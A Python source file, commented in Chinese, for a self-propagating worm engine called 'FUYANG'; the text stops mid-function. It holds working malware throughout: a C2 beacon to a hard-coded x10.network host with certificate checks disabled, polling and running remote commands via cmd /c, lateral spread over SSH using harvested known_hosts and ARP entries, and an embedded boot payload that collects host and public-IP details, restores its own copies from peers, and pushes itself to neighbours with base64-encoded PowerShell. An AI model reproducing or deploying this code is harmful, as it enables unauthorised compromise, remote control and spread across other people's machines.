#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fuyang.py - 病毒式代理引擎 v0.4(真实层重建版)
================================================
只依赖标准库。对指挥端诚实:状态不许比磁盘乐观。

与旧模拟器的区别:
  - 旧版 fuyang.py 在 state.json 里"演"一张网络;本版每个动作都真写磁盘
    (fy2027.json / ack.json),verify 拿磁盘当锚对账。
  - 网络层(心跳/命令队列)由 x10 上的 fy/beat.php + sync.js 承担;
    本引擎是主动传播层的控制面:C2 账本 + 两级授权 + 真实落地 + 看门狗对账。

设计依据:病毒式代理设计.md(第 5/9/10 节)。

用法:
  python fuyang.py ctl status                 # 全网状态 + 待办
  python fuyang.py ctl new <设备> [...]       # 登记设备(可带 --neighbors a,b)
  python fuyang.py ctl bind <设备> [根目录]   # 绑定宿主目录(默认 ./hosts)
  python fuyang.py ctl authorize <设备>       # 授权:未受控 -> 受控
  python fuyang.py ctl land <设备>            # 真落一份 fy2027.json
  python fuyang.py ctl ack <设备> [备注]      # 写回执 ack.json
  python fuyang.py ctl spread <设备>          # 受控设备向白名单未感染邻居扩张
  python fuyang.py ctl verify                 # 磁盘⇄状态对账(漂移则退出码 1)
  python fuyang.py ctl repair [设备]          # 人工修漂移
  python fuyang.py ctl beacon [--c2 URL]      # 向 x10 心跳(顺带领指令)
  python fuyang.py ctl exec --device <D> --command "cmd"  # 指挥端主动真下一条指令并执行
  python fuyang.py ctl gather [设备] [--fresh]      # 收设备信息(读回核心采集的快照)
  python fuyang.py ctl devices                # 真探每台设备可达性
  python fuyang.py ctl set <设备> --host-spec user@host:port  # 配真 ssh 目标(留空=本机通道)
  python fuyang.py ctl infect [--src 设备] [--max-hops N]   # 病毒自传播:自探邻居、自复制、自登记
  python fuyang.py ctl stop / go              # 总闸:全局停播 / 恢复
  python fuyang.py ctl autostart [设备]      # 把可执行体挂计划任务(每5分钟一轮;--off 移除)
  python fuyang.py ctl takeover               # 接管报告(新控制端先读这个)
  python fuyang.py ctl tick                   # 一个心跳周期:TTL 衰减 + 看门狗巡检
"""
import argparse
import hashlib
import json
import os
import re
import socket
import ssl
import subprocess
import tempfile
import datetime as _dt

# CREATE_NO_WINDOW: 无控制台宿主下 curl 子进程不闪黑框
_NO_WIN = 0x08000000 if os.name == 'nt' else 0
import sys
import time
import urllib.parse
import urllib.request

VERSION = 'v0.5-engine'
VIRUS = 'FUYANG'
STATE_FILE = 'state.json'
UNIT_FILE = 'fy2027.json'
UNIT_BAK_FILE = 'fy2027.bak.json'   # 备胎副本:单设备 2 份
BOOT_FILE = 'fy2027_boot.py'        # 可执行体:落地时渲染,目标侧自跑
ACK_FILE = 'ack.json'
LOCK_AGE = 10          # 锁主超过 10 秒视为陈旧可抢
DEFAULT_C2 = 'https://andy80mo.x10.network/fy/beat.php'
MAX_RESURRECTS = 2     # 每台最多自救 2 次,达上限熔断

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE


def _fetch_bytes(url):
    """取URL字节。urllib优先;若撞上x10边缘验证页(按TLS指纹粘性拦截)
    或出错,退到curl——curl指纹不被拦。"""
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'fuyang-engine'})
        with urllib.request.urlopen(req, timeout=15, context=_SSL) as r:
            body = r.read()
        if b'One moment' not in body:
            return body
    except Exception:
        pass
    out = subprocess.run(['curl', '-sk', '--max-time', '20', url],
                         capture_output=True, creationflags=_NO_WIN)
    if out.returncode != 0:
        raise RuntimeError('curl exit %d: %s' % (
            out.returncode, out.stderr.decode('utf-8', 'replace')[:120]))
    return out.stdout


# ---------------------------------------------------------------- 设备可达/执行

LOCAL_KEY = os.path.join(os.path.expanduser('~'), '.ssh', 'id_ed25519')


def ssh_spec(d):
    """设备的 ssh 目标(user@host:port)。无则 None。host_spec 例: user@host:2222"""
    spec = (d.get('host_spec') or '').strip()
    return spec or None


def _ssh_base(spec, extra=None):
    user, _, rest = spec.partition('@')
    host, _, port = rest.partition(':')
    args = ['ssh', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=8',
            '-o', 'StrictHostKeyChecking=accept-new']
    if port:
        args += ['-p', port]
    if os.path.exists(LOCAL_KEY):
        args += ['-i', LOCAL_KEY]
    if extra:
        args += extra
    args.append(f'{user}@{host}')
    return args


def _probe_cmd(spec):
    """可达性探针命令。远端可能是 cmd.exe(无 true)也可能是 sh,两边都能跑。"""
    return 'echo fuyang-probe' if os.name == 'nt' else 'true'


def device_reachable(st, dev):
    """真探:设备此刻能不能下达指令。local=本进程直接跑;ssh=真连一次。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    if not spec:
        return True, 'local(本机即宿主)'
    try:
        r = subprocess.run(_ssh_base(spec) + [_probe_cmd(spec)],
                           capture_output=True, creationflags=_NO_WIN, timeout=20)
        if r.returncode == 0 and b'fuyang-probe' in r.stdout:
            return True, 'ssh ' + spec
        err = r.stderr.decode('utf-8', 'replace').strip()[:120]
        return False, 'ssh %s 不可达(rc=%d %s)' % (spec, r.returncode, err)
    except Exception as e:
        return False, 'ssh %s 探测失败: %s' % (spec, e)


def device_exec(st, dev, cmd_text, timeout=60):
    """真执行一条指令于设备,返回 (ok, 输出, 耗时ms)。local 走 shell;ssh 走远程命令。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    t0 = time.time()
    try:
        if spec:
            argv = _ssh_base(spec) + [cmd_text]
        elif os.name == 'nt':
            # 路径含非 ASCII(如 福羊)时 CreateProcess 宽字符会碰 cp936 控制台
            # 解析坏;写成 gbk 编码的 .cmd 文件再执行才稳。
            fd, tmp = tempfile.mkstemp(suffix='.cmd')
            try:
                with os.fdopen(fd, 'w', encoding='gbk', newline='') as f:
                    f.write(cmd_text + '\r\n')
                argv = ['cmd', '/c', tmp]
            except OSError:
                argv = (['cmd', '/c', cmd_text] if os.name == 'nt'
                        else ['/bin/sh', '-c', cmd_text])
        else:
            argv = ['/bin/sh', '-c', cmd_text]
        r = subprocess.run(argv, capture_output=True, timeout=timeout,
                           creationflags=_NO_WIN)
        dt = int((time.time() - t0) * 1000)
        out = (r.stdout.decode('utf-8', 'replace') +
               r.stderr.decode('utf-8', 'replace')).strip()
        return r.returncode == 0, out[:4000], dt
    except subprocess.TimeoutExpired:
        return False, f'超时(>{timeout}s)', int((time.time() - t0) * 1000)
    except Exception as e:
        return False, f'执行异常: {e}', int((time.time() - t0) * 1000)


def _ssh_run(spec, cmd_text, timeout=25):
    """在远端真跑一条命令,返回 (ok, 合并输出)。"""
    r = subprocess.run(_ssh_base(spec) + [cmd_text],
                       capture_output=True, timeout=timeout, creationflags=_NO_WIN)
    out = (r.stdout.decode('utf-8', 'replace') +
           r.stderr.decode('utf-8', 'replace')).strip()
    return r.returncode == 0, out


def _scp_push(spec, local, remote_path, timeout=40):
    """scp 把本地文件真推到 ssh 宿主。-O 走传统 scp 协议:
    Win32-OpenSSH 的 sftp 需要 sshd_config 里有 Subsystem sftp 行,否则 Connection closed;
    -O 直接走 shell,不依赖该配置。注意 scp 用大写 -P 指端口。"""
    user, _, rest = spec.partition('@')
    host, _, port = rest.partition(':')
    args = ['scp', '-O', '-q', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=8',
            '-o', 'StrictHostKeyChecking=accept-new']
    if port:
        args += ['-P', port]
    if os.path.exists(LOCAL_KEY):
        args += ['-i', LOCAL_KEY]
    args += [local, f'{user}@{host}:{remote_path}']
    r = subprocess.run(args, capture_output=True, timeout=timeout,
                       creationflags=_NO_WIN)
    out = (r.stdout.decode('utf-8', 'replace') +
           r.stderr.decode('utf-8', 'replace')).strip()
    return r.returncode == 0, out


def remote_land(st, dev):
    """把副本真推到 ssh 宿主文件系统,并回读校验。返回 (ok, 说明)。
    不信任 scp 的返回码:推完真读回来比 hash/device 才算落地。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    if not spec:
        return None, '无 host_spec,本机通道即宿主(无需推)'
    ok, home = _ssh_run(spec, 'echo %USERPROFILE%')
    if not ok or not home:
        return False, f'探不到远端家目录: {home[:120]}'
    # 远端目录按设备分,同一宿主上多设备不互覆
    rdir = home.splitlines()[-1].strip().rstrip('/\\') + f'\\fuyang\\{dev}'
    ok, out = _ssh_run(spec, f'if not exist "{rdir}" mkdir "{rdir}"')
    if not ok:
        return False, f'远端建目录失败: {out[:160]}'
    lp = unit_path(st, dev)
    if not os.path.exists(lp):
        return False, f'本地无副本可推(先 ctl land {dev})'
    rfile = rdir + '\\' + UNIT_FILE
    ok, out = _scp_push(spec, lp, rfile)
    if not ok:
        return False, f'scp 推送失败: {out[:200]}'
    # 活核心:远端也 2 份 + 可执行体
    for fn in (UNIT_BAK_FILE, BOOT_FILE):
        lp2 = os.path.join(host_dir(st, dev), fn)
        if os.path.exists(lp2):
            ok2, out2 = _scp_push(spec, lp2, rdir + '\\' + fn)
            if not ok2:
                return False, f'scp 推送 {fn} 失败: {out2[:200]}'
    ok, content = _ssh_run(spec, f'type "{rfile}"')
    if not ok:
        return False, f'推送后回读失败: {content[:160]}'
    try:
        got = json.loads(content)
    except json.JSONDecodeError as e:
        return False, f'回读内容不是 JSON: {e}'
    if got.get('hash') != st['hash'] or got.get('device') != dev:
        return False, ('回读不符: hash=%s device=%s' %
                       (got.get('hash'), got.get('device')))
    d['remote'] = {'path': rfile, 'hash': got['hash'],
                   'verified_at': now(), 'spec': spec}
    audit(st, f'远端落地+回读校验通过: {dev} -> {rfile}')
    return True, rfile


def c2_post(base, params):
    """向 C2 发一个带参 GET(用于 ack)。返回解析后的 dict 或抛异常。"""
    return json.loads(_fetch_bytes(base + '?' + urllib.parse.urlencode(params)).decode('utf-8'))


# ---------------------------------------------------------------- 自传播(infect)

def _host_run(st, d, cmd_text, timeout=25):
    """在设备宿主上跑命令:ssh 设备走远端,本地设备直接跑。"""
    spec = ssh_spec(d)
    if spec:
        return _ssh_run(spec, cmd_text, timeout=timeout)
    r = subprocess.run(['cmd', '/c', cmd_text], capture_output=True,
                       timeout=timeout, creationflags=_NO_WIN)
    out = (r.stdout.decode('utf-8', 'replace') +
           r.stderr.decode('utf-8', 'replace')).strip()
    return r.returncode == 0, out


def _parse_known_hosts(text, cands):
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith('#') or line.startswith('|'):
            continue
        host = line.split()[0]
        m = re.match(r'\[([^\]]+)\](?::(\d+))?$', host)
        if m:
            h, p = m.group(1), m.group(2) or '22'
        elif ':' in host:
            h, p = host.rsplit(':', 1)
        else:
            h, p = host, '22'
        if h:
            cands.add((h, p))


def _candidates_from_host(st, d):
    """单元在自家宿主上找邻居:known_hosts + arp 表。返回候选 spec 集合。
    不是人填的名单,是宿主自己记得/看得见的邻居。"""
    cands = set()
    spec = ssh_spec(d)
    if spec:
        ok, kh = _ssh_run(spec, 'type "%USERPROFILE%\\.ssh\\known_hosts" 2>nul')
        if ok:
            _parse_known_hosts(kh, cands)
    else:
        # 本地设备:直接读文件。不走 cmd —— 嵌套引号在 cmd /c 下会被剥坏,
        # 实测导致 known_hosts 一条都读不到。
        try:
            with open(os.path.join(os.path.expanduser('~'), '.ssh', 'known_hosts'),
                      encoding='utf-8', errors='replace') as f:
                _parse_known_hosts(f.read(), cands)
        except OSError:
            pass
    ok, arpout = _host_run(st, d, 'arp -a' if os.name == 'nt' else 'arp -an')
    if ok:
        for m in re.finditer(r'\b(\d{1,3}(?:\.\d{1,3}){3})\b', arpout):
            ip = m.group(1)
            if ip != '255.255.255.255' and not ip.startswith('224.'):
                cands.add((ip, '22'))
    user = os.environ.get('USERNAME') or 'root'
    if spec:
        user = spec.partition('@')[0] or user
    return {f'{user}@{h}:{p}' for h, p in cands}


def _tcp_open(host, port, timeout=0.35):
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return True
    except OSError:
        return False


def _auth_probe(spec):
    try:
        r = subprocess.run(_ssh_base(spec) + [_probe_cmd(spec)],
                           capture_output=True, timeout=15, creationflags=_NO_WIN)
        return r.returncode == 0 and b'fuyang-probe' in r.stdout
    except Exception:
        return False


def _spec_key(spec):
    user, _, rest = spec.partition('@')
    host, _, port = rest.partition(':')
    return f'{user}@{host.lower()}:{port or "22"}'


def _new_device_name(st, spec, hostname):
    base = re.sub(r'[^a-z0-9_-]', '', (hostname or '').lower()) or 'host'
    if base not in st['devices']:
        return base
    port = spec.partition('@')[2].partition(':')[2] or '22'
    n, i = base, 2
    while n in st['devices']:
        n = f'{base}-{port}-{i}'
        i += 1
    return n


def cmd_infect(st, args):
    """病毒自传播:从带副本的设备出发,自探邻居、真复制、自登记。
    设备名单是繁殖出来的输出,不是人填的输入。"""
    if st['kill_switch']:
        sys.exit('总闸拉着:全局停播')
    src = args.src
    if not src:
        src = next((n for n, d in st['devices'].items()
                    if d.get('bound') and disk_unit(st, n)), None)
        if src is None:
            sys.exit('没有带副本的设备可当传染源(先 ctl land)')
    sd = get_dev(st, src)
    if disk_unit(st, src) is None:
        sys.exit(f'{src} 磁盘上无副本,无物可传')
    registered = {_spec_key(ssh_spec(d)) for d in st['devices'].values() if ssh_spec(d)}
    queue, seen, infected, probed = [(src, 0)], set(), [], 0
    while queue:
        dev, hop = queue.pop(0)
        if hop >= args.max_hops:
            continue
        d = st['devices'][dev]
        cands = sorted(_candidates_from_host(st, d))
        if not cands:
            print(f'  hop{hop + 1} {dev}: 宿主上没有已知邻居(known_hosts/arp 均空)')
        n_controlled = sum(1 for x in st['devices'].values() if x['status'] == 'controlled')
        for spec in cands:
            k = _spec_key(spec)
            if k in seen or k in registered:
                continue
            seen.add(k)
            probed += 1
            host = spec.partition('@')[2].partition(':')[0]
            port = spec.partition('@')[2].partition(':')[2] or '22'
            if not _tcp_open(host, port):
                print(f'  hop{hop + 1} {spec}: 端口不通 -> 跳过')
                continue
            if not _auth_probe(spec):
                print(f'  hop{hop + 1} {spec}: 可达但钥匙未授权 -> 跳过')
                continue
            if n_controlled >= st['budget']:
                print(f'  hop{hop + 1} {spec}: 受控数触顶 budget={st["budget"]} -> 停')
                continue
            ok, hn = _ssh_run(spec, 'hostname')
            name = _new_device_name(st, spec, hn.splitlines()[-1] if hn else 'host')
            st['devices'][name] = {
                'status': 'controlled', 'bound': True, 'host_spec': spec,
                'ttl': 30, 'resurrects': 0, 'hash': st['hash'],
                'pending_ack': False,
                'infected_from': dev, 'infected_at': now(),
            }
            registered.add(k)
            n_controlled += 1
            r = real_land(st, name, via=f'感染:{dev}', args_c2=getattr(args, 'c2', None))
            if r is not True:
                audit(st, f'感染失败: {name} 本地写盘 {r},回滚登记')
                print(f'  hop{hop + 1} {spec}: 本地写盘失败({r}) -> 回滚')
                st['devices'].pop(name, None)
                registered.discard(k)
                n_controlled -= 1
                continue
            ok2, rpath = remote_land(st, name)
            write_ack(st, name, f'感染:{dev}')
            audit(st, f'感染: {dev} -> {name} via {spec} 远端={rpath if ok2 else "推送失败"}')
            print(f'  hop{hop + 1} + {name} (via {spec},源 {dev},'
                  f'远端副本 {rpath if ok2 else "推送失败"})')
            infected.append(name)
            queue.append((name, hop + 1))
    if infected:
        print(f'infect 完成:探了 {probed} 个邻居,新感染 {len(infected)} 台: {", ".join(infected)}')
    else:
        print(f'infect 完成:探了 {probed} 个邻居,无新宿主(端口不通或钥匙未授权)')
    lineage = [(n, d['infected_from'], d.get('host_spec', ''))
               for n, d in st['devices'].items() if d.get('infected_from')]
    if lineage:
        print('繁殖谱系(名单是输出):')
        for n, par, spec in lineage:
            print(f'  {n} <- {par} ({spec})')


# ---------------------------------------------------------------- 基因组

GENOME = {
    "payload": "code-guard",
    "note": "web 层载体(sync.js)已上线 x10;本引擎负责真实宿主层传播",
    "boot": {
        "entry": BOOT_FILE,
        "copies": 2,                      # 单设备 2 份:活动 + 备胎
        "max_active": 1,                  # 最多一个活动实例(单活动锁)
        "rescue": ["standby", "neighbor"],  # 互救:备胎晋升 / 邻机救援
    },
}

BOOT_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""fy2027_boot.py - 福羊活核心可执行体(落地时渲染,独立可跑,仅标准库)。

四件事:
  1) 单活动:抢 fy2027.lock,第二个实例立即退出(备胎不抢活动)。
  2) 互救:活动坏 -> 备胎晋升;双坏 -> ssh 读邻机副本。
  3) 领命:向 C2 心跳 + 领指令,按 id 去重执行(结果记 fy2027.exec.json)。
  4) 自传播:unit 里有 spec/目录的未落地邻居,推一套双份 + 可执行体。
"""
import base64
import json
import os
import subprocess
import sys
import time
import urllib.parse
import urllib.request

# 子进程 stdout 默认 cp936,中文输出会被父进程按 utf-8 解码成乱码;强制 utf-8
for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

HERE = os.path.dirname(os.path.abspath(__file__))
UNIT = os.path.join(HERE, 'fy2027.json')
BAK = os.path.join(HERE, 'fy2027.bak.json')
LOCK = os.path.join(HERE, 'fy2027.lock')
EXECLOG = os.path.join(HERE, 'fy2027.exec.json')
INFO = os.path.join(HERE, 'fy2027.info.json')
C2 = '__C2__'
LOCK_AGE = 60
_NO_WIN = 0x08000000
SSH_FALLBACK = [r'C:\jcode\福羊\sshd-portable\OpenSSH-Win64\ssh.exe']


def now():
    return time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())


def jread(p):
    try:
        with open(p, encoding='utf-8') as f:
            return json.load(f)
    except Exception:
        return None


def jwrite(p, o):
    t = p + '.tmp'
    with open(t, 'w', encoding='utf-8') as f:
        json.dump(o, f, ensure_ascii=False, indent=2)
    os.replace(t, p)


def acquire_lock():
    if os.path.exists(LOCK):
        try:
            if time.time() - os.path.getmtime(LOCK) < LOCK_AGE:
                return False
        except OSError:
            return False
    jwrite(LOCK, {'pid': os.getpid(), 'at': now()})
    return True


def parse_spec(spec):
    up, _, hp = str(spec).rpartition('@')
    host, _, port = hp.partition(':')
    return up, host, port or '22'


def ssh_bin():
    for b in ['ssh'] + SSH_FALLBACK:
        try:
            subprocess.run([b, '-V'], capture_output=True, timeout=5,
                           creationflags=_NO_WIN)
            return b
        except Exception:
            continue
    return None


def ssh_run(ssh, spec, text, timeout=25):
    user, host, port = parse_spec(spec)
    cmd = [ssh, '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=8',
           '-o', 'StrictHostKeyChecking=accept-new', '-p', port]
    r = subprocess.run(cmd + ['%s@%s' % (user, host), text],
                       capture_output=True, timeout=timeout, creationflags=_NO_WIN)
    return r.returncode == 0, r.stdout.decode('utf-8', 'replace')


def healthy(u):
    return bool(u) and u.get('virus') == 'FUYANG'


def localize(u):
    """身份回写:副本可能是从邻机救回的,device/host 写回本机身份,
    否则 verify 会报串台。目录名即设备名(real_land 按 root/<设备> 落盘)。"""
    u['device'] = os.path.basename(HERE)
    u['host'] = HERE
    return u


def collect(u):
    """核心自带信息采集:本机结构化快照 -> fy2027.info.json。
    控制端 ctl gather 读回这份;每轮 boot 都刷,指挥端无需下指令即可拿设备信息。"""
    import platform
    import shutil
    import socket
    info = {
        'device': os.path.basename(HERE),
        'host': HERE,
        'collected_at': now(),
        'hostname': socket.gethostname(),
        'os': '%s %s' % (platform.system(), platform.release()),
        'platform': platform.platform(),
        'python': platform.python_version(),
        'cpu_count': os.cpu_count(),
    }
    try:
        tot, used, free = shutil.disk_usage(HERE)
        info['disk'] = {'total_gb': round(tot / 2.0 ** 30, 1),
                        'free_gb': round(free / 2.0 ** 30, 1)}
    except Exception:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(('8.8.8.8', 80))
        info['ip'] = s.getsockname()[0]
        s.close()
    except Exception:
        pass
    # 公网出口地址:外网回显服务查;拿不到就缺字段,诚实不造假
    for _u in ('https://api.ipify.org', 'https://checkip.amazonaws.com'):
        try:
            _ip = urllib.request.urlopen(_u, timeout=8).read().decode().strip()
            if _ip:
                info['public_ip'] = _ip
                break
        except Exception:
            continue
    info['fuyang'] = {
        'hash': (u or {}).get('hash', ''),
        'device': (u or {}).get('device', ''),
        'neighbors': (u or {}).get('neighbors', []),
        'ttl_left': (u or {}).get('ttl_left'),
        'lock_held': os.path.exists(LOCK),
        'exec_ids': len((jread(EXECLOG) or {}).get('ids', [])),
    }
    jwrite(INFO, info)
    print('collect ok ip=%s public=%s cpu=%s free_gb=%s' % (
        info.get('ip', '?'), info.get('public_ip', '?'), info.get('cpu_count', '?'),
        (info.get('disk') or {}).get('free_gb', '?')))
    return info


def rescue():
    """互救:活动坏先备胎晋升;双坏读邻机副本(名单/同盘兄弟兑底)。"""
    u = jread(UNIT)
    if healthy(u):
        return u, '自检通过'
    bak = jread(BAK)
    if healthy(bak):
        bak = localize(bak)
        jwrite(UNIT, bak)
        jwrite(BAK, bak)
        return bak, '备胎晋升'
    # 双坏:先试名单,再兑底扫同盘兄弟目录(名单随 unit 一起坏了也能救)
    nbrs = list((u or {}).get('neighbors', []) or [])
    if not nbrs:
        try:
            here = os.path.dirname(HERE)
            for d in sorted(os.listdir(here)):
                p = os.path.join(here, d)
                if os.path.isdir(p) and d != os.path.basename(HERE):
                    cand = jread(os.path.join(p, 'fy2027.json'))
                    if healthy(cand):
                        nbrs.append(d)
        except OSError:
            pass
    ps, pd = (u or {}).get('peer_specs', {}), (u or {}).get('peer_dirs', {})
    ssh = ssh_bin()
    for nb in nbrs:
        spec, pdir = ps.get(nb, ''), pd.get(nb, '')
        if not pdir:
            try:
                here = os.path.dirname(HERE)
                pdir = os.path.join(here, nb)
            except OSError:
                pdir = ''
        if spec and ssh:
            ok, out = ssh_run(ssh, spec, 'type "%s/fy2027.json"' % pdir)
            if ok:
                try:
                    got = json.loads(out)
                except Exception:
                    got = None
                if healthy(got):
                    got = localize(got)
                    jwrite(UNIT, got)
                    jwrite(BAK, got)
                    return got, '邻机救援:%s' % nb
        elif pdir and os.path.exists(os.path.join(pdir, 'fy2027.json')):
            got = jread(os.path.join(pdir, 'fy2027.json'))
            if healthy(got):
                got = localize(got)
                jwrite(UNIT, got)
                jwrite(BAK, got)
                return got, '邻机救援:%s(同机盘)' % nb
    return None, '双坏且邻机救不回'


def fetch(base, params):
    r = urllib.request.urlopen(base + '?' + urllib.parse.urlencode(params), timeout=20)
    return json.loads(r.read().decode('utf-8'))


def c2_post(base, params):
    data = urllib.parse.urlencode(params).encode('utf-8')
    r = urllib.request.urlopen(urllib.request.Request(base, data=data), timeout=20)
    return json.loads(r.read().decode('utf-8'))


def mark_done(i):
    e = jread(EXECLOG) or {}
    ids = e.setdefault('ids', [])
    if i not in ids:
        ids.append(i)
    e['ids'] = ids[-200:]
    jwrite(EXECLOG, e)


def beacon(u):
    try:
        params = {'action': 'beat', 'from': u.get('device', 'fy-host')}
        # 把本地 info 快照摘要随心跳附上报,指挥端页面 action=status 直接可见
        info = jread(INFO)
        if info:
            params['info'] = json.dumps(info, ensure_ascii=False)
        j = fetch(C2, params)
        print('beacon ok beats=%s%s' % (j.get('beats'), ' (info up)' if info else ''))
        poll = fetch(C2, {'action': 'poll'})
        e = jread(EXECLOG) or {}
        seen = set(e.get('ids', []))
        for c in poll.get('commands', []):
            if c.get('id') and c['id'] in seen:
                print('  skip done %s' % c['id'])
                continue
            script = (c.get('note') or '').strip() or c.get('cmd') or 'true'
            r = subprocess.run(['cmd', '/c', script], capture_output=True,
                               timeout=60, creationflags=_NO_WIN)
            ok = r.returncode == 0
            out = r.stdout.decode('gbk', 'replace')[:200]
            if c.get('id'):
                mark_done(c['id'])
            try:
                c2_post(C2, {'action': 'ack', 'id': c.get('id', ''),
                             'device': u.get('device', ''),
                             'ok': '1' if ok else '0', 'note': out})
                print('  exec %s -> %s' % (c.get('id', '?'), 'ok' if ok else 'fail'))
            except Exception as ex:
                print('  ack fail: %s' % ex)
    except Exception as ex:
        print('beacon fail: %s(诚实报告)' % ex)


def spread(u):
    """自传播:未落地邻居推双份 + 可执行体。"""
    ssh = ssh_bin()
    for nb in u.get('neighbors', []) or []:
        spec = u.get('peer_specs', {}).get(nb, '')
        pdir = u.get('peer_dirs', {}).get(nb, '')
        if not spec and not pdir:
            continue
        has = False
        if spec and ssh:
            ok, o = ssh_run(ssh, spec, 'if exist "%s/fy2027.json" (echo Y) else (echo N)' % pdir)
            has = ok and o.strip().startswith('Y')
        elif pdir:
            has = os.path.exists(os.path.join(pdir, 'fy2027.json'))
        if has:
            continue
        nu = dict(u)
        nu.update({'device': nb, 'host': pdir, 'spec': spec, 'landed_at': now(),
                   'via': '邻机自播:%s' % u.get('device')})
        b64 = base64.b64encode(json.dumps(nu, ensure_ascii=False, indent=2).encode('utf-8')).decode('ascii')
        boot_src = jread.__self__ if False else open(os.path.join(HERE, 'fy2027_boot.py'), encoding='utf-8').read()
        boot_b64 = base64.b64encode(boot_src.encode('utf-8')).decode('ascii')
        if pdir and os.path.isdir(pdir):
            jwrite(os.path.join(pdir, 'fy2027.json'), nu)
            jwrite(os.path.join(pdir, 'fy2027.bak.json'), nu)
            with open(os.path.join(pdir, 'fy2027_boot.py'), 'w', encoding='utf-8') as f:
                f.write(boot_src)
            print('  self-spread %s: 同机盘直写' % nb)
        elif spec and ssh:
            ps = ('powershell -NoProfile -Command "md \'%s\' -force | Out-Null; '
                  '[IO.File]::WriteAllBytes(\'%s/fy2027.json\', [Convert]::FromBase64String(\'%s\')); '
                  '[IO.File]::WriteAllBytes(\'%s/fy2027.bak.json\', [Convert]::FromBase64String(\'%s\')); '
                  '[IO.File]::WriteAllBytes(\'%s/fy2027_boot.py\', [Convert]::FromBase64String(\'%s\'))"'
                  % (pdir, pdir, b64, pdir, b64, pdir, boot_b64))
            ok, o = ssh_run(ssh, spec, ps, timeout=60)
            print('  self-spread %s: %s' % (nb, 'ok' if ok else 'fail ' + o[:80]))
        else:
            print('  self-spread %s: 无通道' % nb)


def main():
    # --collect-only:控制端下令回传的快路径,只 rescue+采集,不抢锁不广播。
    collect_only = '--collect-only' in sys.argv
    if not collect_only and not acquire_lock():
        print('另一活动实例在跑(单活动),本实例备胎退出')
        return 0
    try:
        u, how = rescue()
        print('self-rescue: %s' % how)
        if u is None:
            return 1
        collect(u)
        if collect_only:
            return 0
        beacon(u)
        spread(u)
    finally:
        if not collect_only:
            try:
                os.remove(LOCK)
            except OSError:
                pass
    return 0


if __name__ == '__main__':
    sys.exit(main())
'''


def virus_hash() -> str:
    blob = json.dumps(GENOME, sort_keys=True, ensure_ascii=False).encode('utf-8')
    return hashlib.sha256(blob).hexdigest()[:8]


# ---------------------------------------------------------------- 状态读写

def now() -> str:
    return time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())


def audit(st, msg):
    st.setdefault('audit', []).append({'at': now(), 'msg': msg})
    st['audit'] = st['audit'][-200:]          # 账本封顶,防爆盘


def load_state(path):
    if os.path.exists(path):
        with open(path, 'r', encoding='utf-8') as f:
            return json.load(f)
    return {
        'revision': 0, 'version': VERSION,
        'virus': VIRUS, 'hash': virus_hash(),
        'kill_switch': False, 'dry_run': False, 'budget': 10,
        'real_root': os.path.abspath('hosts'),
        'devices': {}, 'whitelist': {},
    }


def save_state(path, st, stale_warn=False):
    lock = path + '.lock'
    # 抢排他锁:锁主崩溃 10 秒后视为陈旧可抢(设计文档·控制端外化)
    if os.path.exists(lock):
        try:
            if time.time() - os.path.getmtime(lock) < LOCK_AGE:
                raise RuntimeError('另一个控制端正在写状态,稍后再试')
        except OSError:
            pass
    os.makedirs(os.path.dirname(lock) or '.', exist_ok=True)
    with open(lock, 'w', encoding='utf-8') as f:
        f.write(str(os.getpid()))
    try:
        if stale_warn:
            audit(st, '并发写警告:基于旧状态覆盖落盘')
        st['revision'] = st.get('revision', 0) + 1
        tmp = path + '.tmp'
        with open(tmp, 'w', encoding='utf-8') as f:
            json.dump(st, f, ensure_ascii=False, indent=2)
        os.replace(tmp, path)
    finally:
        try:
            os.remove(lock)
        except OSError:
            pass


def get_dev(st, name):
    d = st['devices'].get(name)
    if d is None:
        sys.exit(f'拓扑外设备: {name}(先 ctl new {name})')
    return d


# ---------------------------------------------------------------- 真实层

def host_dir(st, dev):
    d = get_dev(st, dev)
    return os.path.join(st['real_root'], dev)


def unit_path(st, dev):
    return os.path.join(host_dir(st, dev), UNIT_FILE)


def disk_unit(st, dev):
    p = unit_path(st, dev)
    if not os.path.exists(p):
        return None
    try:
        with open(p, 'r', encoding='utf-8') as f:
            return json.load(f)
    except (json.JSONDecodeError, OSError):
        return {'__broken__': True}


def _unit_neighbors(st, dev):
    """活核心邻居:白名单 ∪ 反向白名单(谁把我当邻居) ∪ 对端已落 unit 的 neighbors。去重保序。"""
    out = list(st.get('whitelist', {}).get(dev, []))
    for w, lst in st.get('whitelist', {}).items():
        if dev in lst and w not in out:
            out.append(w)
    for nb in list(out):
        d = st['devices'].get(nb)
        if not d or not d.get('bound'):
            continue
        u = disk_unit(st, nb)
        if isinstance(u, dict):
            for x in u.get('neighbors', []) or []:
                if x not in out:
                    out.append(x)
    return [x for x in out if x in st['devices'] and x != dev]


def _peer_specs(st):
    return {k: st['devices'][k].get('host_spec', '') or '' for k in st['devices']}


def real_land(st, dev, via='主动推送', args_c2=None):
    """真写一份 fy2027.json。写不进就返回 False,状态不动。"""
    d = get_dev(st, dev)
    if not d.get('bound'):
        return 'unbound'
    hdir = host_dir(st, dev)
    os.makedirs(hdir, exist_ok=True)
    unit = {
        'virus': VIRUS, 'hash': st['hash'],
        'device': dev, 'host': hdir, 'spec': d.get('host_spec', ''),
        'landed_at': now(), 'from': st.get('seed', 'engine'), 'via': via,
        'payload': GENOME, 'ttl_left': d.get('ttl', 30),
        # 活核心:邻居 = 白名单 ∪ 对端指认的邻居(去重保序)
        'neighbors': _unit_neighbors(st, dev),
        'peer_specs': _peer_specs(st),
